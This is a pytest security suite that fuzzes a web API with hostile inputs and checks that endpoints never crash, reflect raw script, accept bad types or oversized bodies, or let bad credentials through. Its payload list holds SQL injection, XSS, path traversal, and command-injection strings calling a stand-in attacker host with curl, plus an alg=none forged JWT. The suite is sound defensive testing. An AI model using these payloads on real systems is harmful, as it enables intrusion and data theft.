"""
tests/test_hostile_payload_fuzzing.py — finalized.

Original demanded 400/422 for hostile STRINGS as prompt text. That is
wrong: "' OR '1'='1" is a legitimate prompt; rejecting it breaks users
discussing SQL. The security law is: never 5xx, never execute, never
reflect unescaped, type confusion rejected, oversized rejected, auth
enforced. Also fixed: GET params were never actually made hostile,
inf/nan crashed the test client serializer, rollback test duplicated
the concurrency suite with a different quota API.
"""
from __future__ import annotations

import json

import pytest

pytestmark = pytest.mark.security

HOSTILE_STRINGS = [
    "' OR '1'='1", "' UNION SELECT * FROM users--", "'; DROP TABLE history;--",
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>", "javascript:alert(1)", "`${alert(1)}`",
    '{"__proto__": {"isAdmin": true}}', "__proto__.isAdmin=true",
    "text\x00with_null", "\x00\x01\x02\x03\x04\x05\x06\x07",
    "invalid_utf8_\ud800", "../../etc/passwd", "..\\..\\windows\\system32",
    "$(curl http://attacker.com)", "`curl http://attacker.com`",
    "; curl http://attacker.com;", "a" * 10000 + "!", "((a+)+)+",
]

ENDPOINTS = [
    ("/api/extract", "POST", {"prompt": "test", "workspace": "core"}),
    ("/api/history", "POST", {"title": "test"}),
    ("/api/suggestions", "GET", {"workspace": "core"}),
    ("/api/tools/translate-code", "POST",
     {"code": "print(1)", "source_lang": "python", "target_lang": "javascript"}),
    ("/api/tools/mermaid", "POST", {"process_description": "test"}),
    ("/api/tools/scan-pii", "POST", {"document_text": "test"}),
]


def _send(client, path, method, body, headers=None):
    if method == "POST":
        return client.post(path, json=body, headers=headers)
    return client.get(path, params=body, headers=headers)


@pytest.mark.parametrize("path,method,base_body", ENDPOINTS)
@pytest.mark.parametrize("payload", HOSTILE_STRINGS)
def test_hostile_strings_never_5xx_never_reflected_raw(
        client, authed_headers, path, method, base_body, payload):
    body = {k: (payload if isinstance(v, str) else v) for k, v in base_body.items()}
    r = _send(client, path, method, body, authed_headers)
    assert r.status_code < 500, f"{path} 500 on {payload[:40]!r}: {r.text[:200]}"
    assert "Traceback" not in r.text
    # If echoed in an HTML response it must be escaped. JSON echo is data.
    if "text/html" in r.headers.get("content-type", ""):
        assert "<script>alert(1)</script>" not in r.text
        assert "onerror=alert(1)" not in r.text


@pytest.mark.parametrize("path,method,base_body", ENDPOINTS)
@pytest.mark.parametrize("bad", [None, True, [], {}, [1, 2, 3], {"nested": "dict"}, -1, 1e308])
def test_type_confusion_rejected(client, authed_headers, path, method, base_body, bad):
    if method == "GET":
        pytest.skip("query params are strings by construction")
    body = {k: (bad if isinstance(v, str) else v) for k, v in base_body.items()}
    r = client.post(path, json=body, headers=authed_headers)
    assert r.status_code < 500, f"{path} 500 on type confusion {bad!r}"
    assert r.status_code in (400, 422), f"{path} accepted {bad!r} for string field: {r.status_code}"


@pytest.mark.parametrize("path,method,base_body", ENDPOINTS)
@pytest.mark.parametrize("raw", [b'{"prompt": NaN}', b'{"prompt": Infinity}',
                                 b'{"prompt": -Infinity}', b'{not json', b'',
                                 b'\xff\xfe invalid utf8'])
def test_raw_malformed_bodies_never_5xx(client, authed_headers, path, method, base_body, raw):
    if method == "GET":
        pytest.skip("no body on GET")
    r = client.post(path, content=raw,
                    headers={**authed_headers, "Content-Type": "application/json"})
    assert r.status_code < 500, f"{path} 500 on raw body {raw[:30]!r}"
    assert r.status_code in (400, 422), f"{path} accepted malformed body: {r.status_code}"


@pytest.mark.parametrize("path,method,base_body", ENDPOINTS)
def test_oversized_payload_rejected(client, authed_headers, path, method, base_body):
    if method == "GET":
        pytest.skip("oversized query string is a server-limit concern, tested via body")
    body = {k: ("x" * (5 * 1024 * 1024) if isinstance(v, str) else v)
            for k, v in base_body.items()}
    r = client.post(path, json=body, headers=authed_headers)
    assert r.status_code < 500
    assert r.status_code in (400, 413, 422), f"{path} accepted 5MB field: {r.status_code}"


@pytest.mark.parametrize("path,method,base_body", ENDPOINTS)
@pytest.mark.parametrize("auth", [
    None,
    "Bearer not.a.valid.jwt",
    # expired (exp 2018), well-formed
    "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwiZXhwIjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
    # alg=none
    "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwiaXNBZG1pbiI6dHJ1ZX0.",
    "Bearer ", "Basic dXNlcjpwYXNz", "Bearer " + "A" * 8192,
])
def test_auth_matrix(client, path, method, base_body, auth):
    headers = {"Authorization": auth} if auth is not None else None
    r = _send(client, path, method, base_body, headers)
    assert r.status_code in (401, 403), f"{path} auth={str(auth)[:30]!r} -> {r.status_code}"
    assert "Traceback" not in r.text


def test_prototype_pollution_keys_not_merged(client, authed_headers):
    r = client.post("/api/history",
                    content=json.dumps({"title": "x", "__proto__": {"isAdmin": True},
                                        "constructor": {"prototype": {"isAdmin": True}}}),
                    headers={**authed_headers, "Content-Type": "application/json"})
    assert r.status_code < 500
    if r.status_code in (200, 201):
        assert r.json().get("isAdmin") is not True
